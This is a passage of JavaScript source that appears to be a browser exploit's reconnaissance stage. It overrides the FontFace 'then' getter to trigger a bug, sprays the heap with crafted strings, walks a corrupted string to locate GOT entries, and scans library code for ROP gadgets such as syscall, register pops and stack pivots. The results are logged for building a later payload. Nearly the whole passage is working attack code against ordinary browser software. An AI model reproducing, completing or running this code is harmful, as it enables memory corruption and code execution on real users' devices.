          .join(','),
      );
    }
  }
  for (let i = 0; i < GOT_BASE_CANDIDATES.length; i++) {
    const base = GOT_BASE_CANDIDATES[i];
    const h = wantHits.get(base);
    const fields = GOT_CAND_OFFSETS.map(
      (q) => q[0] + '=0x' + q[1].toString(16) + '@' + hex64(h[q[0]] || 0),
    ).join('|');
    const lj = h.lj || 0;
    const sj = h.sj || 0;
    fr_log(
      'MEASURE-GOT-CAND-0x' + base.toString(16),
      fields +
        '|ljMinusSj=' + offhex(lj - sj) +
        '|ljLib=' + (fr_is_lib_ptr(lj) ? 1 : 0) +
        '|sjLib=' + (fr_is_lib_ptr(sj) ? 1 : 0),
    );
  }
  // Find setjmp/longjmp-like GOT pairs: close values (0x50 apart in 14.20)
  // at two slots 0x1610 apart (GOT+0x3e38 vs GOT+0x2828).
  const pairStrict = [];
  const pairHits = [];
  for (let i = 0; i < sorted.length; i++) {
    for (let j = i + 1; j < sorted.length; j++) {
      const dv = sorted[j].value - sorted[i].value;
      if (dv > 0x200) break;
      const ds = Math.abs(sorted[j].slot - sorted[i].slot);
      if (dv > 0 && ds >= 0x400 && ds <= 0x4000) {
        const text =
          '0x' + sorted[i].slot.toString(16) + '@' + hex64(sorted[i].value) +
          '~0x' + sorted[j].slot.toString(16) + '@' + hex64(sorted[j].value) +
          '|dv=' + offhex(dv) + '|ds=' + offhex(sorted[j].slot - sorted[i].slot);
        if (dv === 0x50 && ds === 0x1610 && pairStrict.length < 12) pairStrict.push(text);
        if (pairHits.length < 36) pairHits.push(text);
      }
    }
  }
  fr_log('MEASURE-GOT-PAIR-STRICT-COUNT', String(pairStrict.length));
  for (let i = 0; i < pairStrict.length && i < 12; i += 3) {
    fr_log('MEASURE-GOT-PAIR-STRICT-' + (i / 3), pairStrict.slice(i, i + 3).join(' | '));
  }
  fr_log('MEASURE-GOT-PAIR-COUNT', String(pairHits.length));
  for (let i = 0; i < pairHits.length && i < 18; i += 3) {
    fr_log('MEASURE-GOT-PAIR-' + (i / 3), pairHits.slice(i, i + 3).join(' | '));
  }
}
//#endregion

//#region text gadget scan (VT-relative window)
const GADGETS = [
  { name: 'syscall_ret', pat: [0x0f, 0x05, 0xc3], max: 16 },
  { name: 'pop_rax_ret', pat: [0x58, 0xc3], max: 12 },
  { name: 'pop_rdi_ret', pat: [0x5f, 0xc3], max: 12 },
  { name: 'pop_rsi_ret', pat: [0x5e, 0xc3], max: 12 },
  { name: 'pop_rdx_ret', pat: [0x5a, 0xc3], max: 12 },
  { name: 'pop_rcx_ret', pat: [0x59, 0xc3], max: 12 },
  { name: 'pop_r8_ret', pat: [0x41, 0x58, 0xc3], max: 12 },
  { name: 'pop_r9_ret', pat: [0x41, 0x59, 0xc3], max: 12 },
  { name: 'pop_rsp_ret', pat: [0x5c, 0xc3], max: 12 },
  { name: 'store_rax_rdi_ret', pat: [0x48, 0x89, 0x07, 0xc3], max: 12 },
  { name: 'store_rax_rax_ret', pat: [0x48, 0x89, 0x00, 0xc3], max: 12 },
  { name: 'xchg_rax_rsp_ret', pat: [0x48, 0x94, 0xc3], max: 8 },
  { name: 'xchg_rsp_rdi_ret', pat: [0x48, 0x87, 0xe7, 0xc3], max: 8 },
  { name: 'mov_rsp_ptr_rdi_ret', pat: [0x48, 0x8b, 0x27, 0xc3], max: 8 },
  { name: 'mov_rsp_rdi', pat: [0x48, 0x89, 0xfc], max: 8 },
  { name: 'leave_ret', pat: [0xc9, 0xc3], max: 8 },
  { name: 'capture_mov_ptr_rdi_rsp', pat: [0x48, 0x89, 0x27], max: 16 },
  { name: 'capture_mov_ptr_rdi_d_rsp', pat: [0x48, 0x89, 0x67], max: 12 },
  { name: 'pivot_mov_rsp_ptr_rdi_d', pat: [0x48, 0x8b, 0x67], max: 12 },
  { name: 'call_rdi', pat: [0xff, 0xd7], max: 4 },
  { name: 'call_m_rdi', pat: [0xff, 0x17], max: 4 },
  { name: 'jmp_m_rdi', pat: [0xff, 0x27], max: 4 },
  { name: 'call_rax', pat: [0xff, 0xd0], max: 4 },
  { name: 'jmp_rax', pat: [0xff, 0xe0], max: 4 },
];

function fr_ctx_hex(off, patLen, len) {
  const start = Math.max(0, off - 4);
  const end = Math.min(len, off + patLen + 4);
  let out = '';
  for (let i = start; i < end; i++) {
    const b = fr_corrupted.charCodeAt(i) & 255;
    out += (b < 16 ? '0' : '') + b.toString(16);
  }
  return out;
}

async function fr_scan_text() {
  const vt = fr_vt_num();
  const chunk = Math.min(TEXT_SCAN_CHUNK, Number(fr_corrupted.length) || TEXT_SCAN_CHUNK);
  const firstMap = new Array(256).fill(null);
  for (let gi = 0; gi < GADGETS.length; gi++) {
    const g = GADGETS[gi];
    g.count = 0;
    g.hits = [];
    g.logged = 0;
    if (!firstMap[g.pat[0]]) firstMap[g.pat[0]] = [];
    firstMap[g.pat[0]].push(g);
  }
  let chunks = 0;
  let bytes = 0;
  function flushGadgets(label) {
    for (let gi = 0; gi < GADGETS.length; gi++) {
      const g = GADGETS[gi];
      const pending = g.hits.slice(g.logged);
      g.logged = g.hits.length;
      if (!pending.length) continue;
      fr_log('MEASURE-GADGET-COUNT-' + g.name, g.count + '|win=' + label);
      for (let i = 0; i < pending.length && i < 24; i += 6) {
        fr_log(
          'MEASURE-GADGET-' + g.name + '-' + label + '-' + (i / 6),
          pending
            .slice(i, i + 6)
            .map((h) => offhex(h.delta) + ':' + h.ctx)
            .join(','),
        );
      }
    }
  }
  async function scanWindow(label, startAbs, size, note) {
    if (size <= 0) return;
    const chunksTotal = Math.ceil(size / chunk);
    fr_log(
      'MEASURE-TEXT-WIN',
      label +
        '|startDelta=' + offhex(startAbs - vt) +
        '|endDelta=' + offhex(startAbs + size - vt) +
        '|size=0x' + size.toString(16) +
        '|chunk=0x' + chunk.toString(16) +
        '|chunks=' + chunksTotal +
        '|cycles=' + fr_stage +
        (note ? '|' + note : ''),
    );
    for (let ci = 0; ci < chunksTotal; ci++) {
      if (fr_stage + 3 + 4 > FR_MAX_CYCLES) {
        fr_log('MEASURE-TEXT-SKIP', label + '|cycleBudget|stage=' + fr_stage + '|idx=' + ci + '/' + chunksTotal + '|max=' + FR_MAX_CYCLES);
        flushGadgets(label);
        return;
      }
      const off = ci * chunk;
      const len = Math.min(chunk, size - off);
      const addr = startAbs + off;
      if (len > Number(fr_corrupted.length)) {
        fr_log('MEASURE-TEXT-SKIP', label + '|lenTooLong|idx=' + ci + '/' + chunksTotal + '|len=0x' + len.toString(16));
        flushGadgets(label);
        return;
      }
      fr_sync_redirect(addr, 'TEXT-' + label + '-' + ci);
      chunks++;
      const scanEnd = len - 4;
      for (let i = 0; i < scanEnd; i++) {
        const b = fr_corrupted.charCodeAt(i) & 255;
        const cands = firstMap[b];
        if (!cands) continue;
        for (let gi = 0; gi < cands.length; gi++) {
          const g = cands[gi];
          if (g.count >= g.max) continue;
          let ok = true;
          for (let pi = 1; pi < g.pat.length; pi++) {
            if ((fr_corrupted.charCodeAt(i + pi) & 255) !== g.pat[pi]) {
              ok = false;
              break;
            }
          }
          if (ok) {
            g.count++;
            const hitAbs = addr + i;
            g.hits.push({
              delta: hitAbs - vt,
              ctx: fr_ctx_hex(i, g.pat.length, len),
            });
          }
        }
      }
      bytes += len;
      if (ci === 0 || ci === chunksTotal - 1 || ci % 8 === 7) {
        fr_log(
          'MEASURE-TEXT-CHUNK',
          label +
            '|idx=' + ci + '/' + chunksTotal +
            '|delta=' + offhex(addr - vt) +
            '|len=0x' + len.toString(16) +
            '|cycles=' + fr_stage,
        );
      }
      await fr_yield(0);
    }
    flushGadgets(label);
  }
  if (fr_is_lib_ptr(fr_client_slot4)) {
    await scanWindow(
      'SLOT4',
      fr_client_slot4 - SLOT4_WIN_BACK,
      SLOT4_WIN_BACK + SLOT4_WIN_FWD,
      'slot4=' + hex64(fr_client_slot4),
    );
  } else {
    fr_log('MEASURE-TEXT-WIN-SKIP', 'SLOT4|slot4=' + hex64(fr_client_slot4));
  }
  await scanWindow('TAIL', vt - TAIL_WIN_START, TAIL_WIN_START - TAIL_WIN_END, 'vt=' + hex64(vt));
  fr_log('MEASURE-TEXT-DONE', 'bytes=0x' + bytes.toString(16) + '|chunks=' + chunks + '|cycles=' + fr_stage);
  for (let gi = 0; gi < GADGETS.length; gi++) {
    fr_log('MEASURE-GADGET-TOTAL-' + GADGETS[gi].name, String(GADGETS[gi].count));
  }
}
//#endregion

//#region prepare/entry
function fr_prepare() {
  for (let i = 0; i < FR_MAX_CYCLES; i++) {
    const c = document.createElement('canvas');
    c.width = c.height = 10;
    c.id = 'frc' + (i + 1);
    c.style.display = 'none';
    document.body.appendChild(c);
    fr_ctx.push(c.getContext('2d'));
    fr_keep.push([]);
    fr_spray.push([]);
  }
  while (font_sets.length < 3) font_sets.push(new FontFaceSet([]));

  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get: function () {
      if (fr_in_getter) return undefined;
      fr_in_getter = true;
      const s = fr_stage;
      try {
        if (s === 1) {
          fr_inner_sizes('FR1', fr_keep[0], 'S1', 'a');
          for (let i = 0; i < 400; i++) fr_spray[0].push(String.fromCharCode(0).repeat(824));
        } else if (s === 2) {
          fr_inner_sizes('FR2', fr_keep[1], 'S2', 'a');
          fr_make_forge_spray(fr_s_alloc_lo, fr_s_alloc_hi, 400, fr_spray[1]);
        } else {
          const d = fr_plan[s];
          if (!d) throw new Error('UNINITIALIZED-CYCLE-' + s);
          fr_inner_sizes('FR' + s, fr_keep[s - 1], 'S' + s, String.fromCharCode(d.from));
          fr_make_forge_spray(d.targetLo, d.targetHi, 500, fr_spray[s - 1]);
        }
      } catch (e) {
        fr_log('S' + s + '-ERR', e.name + ':' + e.message);
      }
      fr_in_getter = false;
      return undefined;
    },
  });
}

function check_environment() {
  if (
    typeof FontFace === 'undefined' ||
    typeof FontFaceSet !== 'function' ||
    !document.fonts ||
    typeof document.fonts.load !== 'function' ||
    !FontFaceSet.prototype ||
    typeof FontFaceSet.prototype.add !== 'function' ||
    typeof FontFaceSet.prototype.has !== 'function' ||
    typeof FontFaceSet.prototype.delete !== 'function' ||
    typeof ArrayBuffer === 'undefined' ||
    typeof Uint8Array === 'undefined' ||
    typeof Uint32Array === 'undefined' ||
    typeof DataView === 'undefined' ||
    typeof TextEncoder === 'undefined' ||
    typeof navigator === 'undefined' ||
    typeof navigator.sendBeacon !== 'function'
  ) {
    verdict('MEASURE_FAIL MISSING_API', false);
    return false;
  }
  return true;
}

async function fontseg_measure_main() {
  if (!check_environment()) return { ok: false, verdict: 'MISSING_API' };
  fr_log(
    'MEASURE-ENV',
    'rid=' + RUN_ID +
      '|ua=' + navigator.userAgent +
      '|fw=' + FW_VERSION +
      '|offsetCalibrated=' + (typeof OFFSETS !== 'undefined' && OFFSETS.calibrated ? 1 : 0) +
      '|geomCalibrated=' + (typeof GEOMETRY !== 'undefined' && GEOMETRY.calibrated ? 1 : 0),
  );
  try {
    new Worker('/hb.js');
  } catch (ignore_hb) {}
  fr_prepare();
  setTimeout(() => {
    if (!terminal) verdict('MEASURE_FAIL INCONCLUSIVE_TIMEOUT cycles=' + fr_stage, false);
  }, 300000);
  fr_init_stage_one();
  return new Promise((resolve) => {
    const timer = setInterval(() => {
      if (terminal) {
        clearInterval(timer);
        resolve({ ok: last_verdict_ok, verdict: 'done' });
      }
    }, 250);
  });
}
//#endregion
